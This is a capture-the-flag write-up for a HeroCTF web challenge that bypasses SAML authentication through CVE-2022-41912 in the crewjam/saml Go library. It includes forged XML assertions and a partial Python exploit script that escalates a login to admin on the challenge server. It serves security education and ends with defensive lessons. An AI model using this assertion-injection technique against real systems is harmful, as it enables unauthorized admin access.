# SAM (SAMLevinson) - HeroCTF 2025 Writeup

**Category:** Web
**Points:** 445
**Difficulty:** Medium
**Flag:** `Hero{S4ML_3XPL01T_FR0M_CR3J4M}`

## The Challenge

We're given a "Sam Levinson fan club website" (lol) with a login page. The hint tells us:
- It's a 2022 CVE
- It involves Golang and SAML
- We have working credentials: `user:oyJPNYd3HgeBkaE%!rP#dZvqf2z*4$^qcCW4V6WM`
- No brute forcing needed

## What's SAML?

SAML (Security Assertion Markup Language) is basically a way for websites to let you log in using a separate identity provider. Think "Login with Google" but for enterprise stuff. The identity provider (IDP) sends back a signed XML document saying "yep, this is definitely John from Accounting."

The key word here is **signed** - the XML response is cryptographically signed so you can't just edit it to say you're the admin... or can you?

## Finding the Vulnerability

Googling "2022 CVE Golang SAML" quickly points us to **CVE-2022-41912** - a bug in the popular `crewjam/saml` Go library.

The bug is hilariously simple: if you send a SAML response with **two** Assertion elements (the part that says who you are), the library:
1. Checks the signature on the first one ✓
2. Then happily reads data from BOTH assertions and merges them together 🤦

So if the first assertion says "uid=user" (signed and legit) and the second says "uid=admin" (unsigned, we added it), the app sees BOTH and thinks you're both user AND admin.

## The Exploit

### Step 1: Log in normally

First, we go through the normal SAML login flow with our legit credentials. This gives us a properly signed SAML response that looks something like:

```xml
<samlp:Response>
  <saml:Assertion ID="id-abc123...">
    <!-- signature here - proves this is legit -->
    <saml:AttributeStatement>
      <saml:Attribute Name="uid">
        <saml:AttributeValue>user</saml:AttributeValue>
      </saml:Attribute>
      <saml:Attribute Name="eduPersonAffiliation">
        <saml:AttributeValue>Users</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>
```

### Step 2: Add our evil assertion

We just... append another assertion right after the first one. The trick is:
- Use the **same ID** as the signed assertion
- Include the `InResponseTo` attribute so the server thinks it's a valid response

```xml
<samlp:Response>
  <saml:Assertion ID="id-abc123...">
    <!-- legit signed assertion saying we're "user" -->
  </saml:Assertion>

  <!-- OUR EVIL ADDITION -->
  <saml:Assertion ID="id-abc123...">  <!-- same ID! -->
    <saml:AttributeStatement>
      <saml:Attribute Name="uid">
        <saml:AttributeValue>admin</saml:AttributeValue>
      </saml:Attribute>
      <saml:Attribute Name="eduPersonAffiliation">
        <saml:AttributeValue>Administrators</saml:AttributeValue>
      </saml:Attribute>
    </saml:AttributeStatement>
  </saml:Assertion>
</samlp:Response>
```

### Step 3: Profit

Send the modified response to the app. The vulnerable library:
1. Sees the first assertion is signed ✓
2. Sees the second assertion has the same ID, assumes it's the same one
3. Merges all the attributes together
4. Now we have `uid: ["user", "admin"]` and `eduPersonAffiliation: ["Users", "Administrators"]`

The app checks if we're in the "Administrators" group... and we are! Flag unlocked.

## The Python Script

Here's the exploit in action:

```python
import requests
import base64
import jwt
import re

session = requests.Session()

# 1. Start the SAML flow
r = session.get("http://web.heroctf.fr:8080/flag", allow_redirects=True)

# 2. Log in to IDP with legit creds
login_data = {
    'user': 'user',
    'password': 'oyJPNYd3HgeBkaE%!rP#dZvqf2z*4$^qcCW4V6WM',
    'SAMLRequest': # extracted from form,
    'RelayState': # extracted from form
}
r2 = session.post("http://web.heroctf.fr:8081/sso", data=login_data)

# 3. Get the SAML response and decode it
saml_response = base64.b64decode(# from form).decode()

# 4. Extract the assertion ID and request ID
assertion_id = re.search(r'ID="([^"]+)"', saml_response).group(1)
request_id = # from the saml_ cookie JWT

# 5. Craft our evil assertion
evil_assertion = f'''<saml:Assertion ID="{assertion_id}" ...>
  <saml:Subject>
    <saml:SubjectConfirmationData InResponseTo="{request_id}" .../>
  </saml:Subject>
  <saml:AttributeStatement>
    <saml:Attribute Name="uid">
      <saml:AttributeValue>admin</saml:AttributeValue>
    </saml:Attribute>
    <saml:Attribute Name="eduPersonAffiliation">
      <saml:AttributeValue>Administrators</saml:AttributeValue>
    </saml:Attribute>
  </saml:AttributeStatement>
</saml:Assertion>'''

# 6. Insert it after the legit assertion
modified = saml_response.replace('</saml:Assertion>',
                                  '</saml:Assertion>' + evil_assertion)

# 7. Send it and get the flag!
r3 = session.post("http://web.heroctf.fr:8080/saml/acs",
                   data={'SAMLResponse': base64.b64encode(modified.encode())})
```

## Lessons Learned

1. **Never trust XML structure** - Just because one part is signed doesn't mean everything in the document is trustworthy
2. **Signature verification is tricky** - You need to verify WHAT is signed, not just that A signature exists
3. **Keep your dependencies updated** - This was fixed in crewjam/saml v0.4.9 back in 2022

## References

- [CVE-2022-41912 Advisory](https://github.com/advisories/GHSA-j2jp-wvqg-wc2g)
- [crewjam/saml Security Advisory](https://github.com/crewjam/saml/security/advisories/GHSA-j2jp-wvqg-wc2g)
- [Mattermost Blog on Go XML Vulnerabilities](https://mattermost.com/blog/coordinated-disclosure-go-xml-vulnerabilities/)

---

*Fun fact: The challenge name "SAMLevinson" is a pun on Sam Levinson (creator of Euphoria) and SAML. The flag even references "CREWJAM" - the name of the vulnerable library!*
